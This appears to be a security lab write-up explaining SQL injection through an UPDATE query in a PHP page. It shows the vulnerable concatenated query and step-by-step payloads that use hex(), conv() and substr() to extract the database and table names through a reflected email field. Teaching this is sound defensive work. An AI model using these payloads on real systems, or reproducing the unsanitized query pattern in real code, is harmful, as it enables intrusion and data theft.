# Lab 3 — Data Exfiltration Using SQLi in an UPDATE Statement

## Vulnerable code (`lab3.php`)

The session is hard-coded to `userid = 1` (already authenticated as **Captain Darkshade**), and the user-controlled `email` field is concatenated straight into an `UPDATE` query with no sanitization:

```php
$query = "UPDATE employee SET email = '" . $_POST["email"] . "' WHERE id =" . $_SESSION["userid"] . ";";
```

Because the updated value is immediately echoed back to the page (`Your current email address: ...`), this blind/semi-blind `UPDATE` injection can be turned into a **data exfiltration channel**: whatever we make `email` equal to gets displayed back to us, so we just need to make `email` equal to a subquery that leaks database contents.

![Vulnerable query](image1.png)

## Step 1 — Find the database name

The injection converts the database name to its hex representation, then to a decimal number, using nested `conv()` / `hex()` functions so the payload stays inside a single numeric-looking string:

```sql
1' * conv(hex(database()), 16, 10) * '1
```

![Payload converting database() to decimal via hex/conv](image2.png)

Submitting it returns a big decimal number in the email field:

![Response showing decimal-encoded database name](image3.png)

Reversing the encoding in a local MySQL client — `unhex(conv(1684302185, 10, 16))` — decodes it back to the database name:

![Decoding the number back to a string: ddii](image4.png)

**Database name: `ddii`**

## Step 2 — Find the first table name

Next we pull the first table name from `information_schema.tables` for the current database, encoding it the same way:

```sql
1' * conv(hex((select table_name from information_schema.tables where table_schema = database() limit 1 offset 1)), 16, 10) * '1
```

![Payload selecting the table name from information_schema](image5.png)

This returns another large decimal value:

![Response showing decimal-encoded table name](image6.png)

## Step 3 — Decode it in chunks with SUBSTR

The full table name is too long to convert to decimal in one shot, so it's pulled out 6 characters at a time with `substr(..., offset, length)`:

**Characters 1–6:**

```sql
1' * conv(hex(substr((select table_name from information_schema.tables where table_schema = database() limit 1 offset 1), 1, 6)), 16, 10) * '1
```

![Payload for substring 1–6](image7.png)

![Response for substring 1–6](image8.png)

Decoded locally: `unhex(conv(111520711995257, 10, 16))` → **`employ`**

![Decoding substring 1–6 to "employ"](image9.png)

**Characters 7–12:**

```sql
1' * conv(hex(substr((select table_name from information_schema.tables where table_schema = database() limit 1 offset 1), 7, 6)), 16, 10) * '1
```

![Payload for substring 7–12](image10.png)

![Response for substring 7–12](image11.png)

Decoded locally: `unhex(conv(25957, 10, 16))` → **`ee`** (the remaining 2 characters)

![Decoding substring 7–12 to "ee"](image12.png)

## Result

Concatenating the decoded chunks (`employ` + `ee`) gives the table name:

**Table name: `employee`**

## Takeaway

Even an `UPDATE` statement that never directly returns rows can be abused for full data exfiltration if (a) user input is concatenated unsanitized into the query and (b) the updated value is reflected back on the page. Converting extracted strings to numeric form (`hex()` / `conv()`) lets an attacker smuggle arbitrary text through a field that expects to display a single value, bypassing naive output filtering that only worries about quotes or SQL keywords appearing in the *response*.
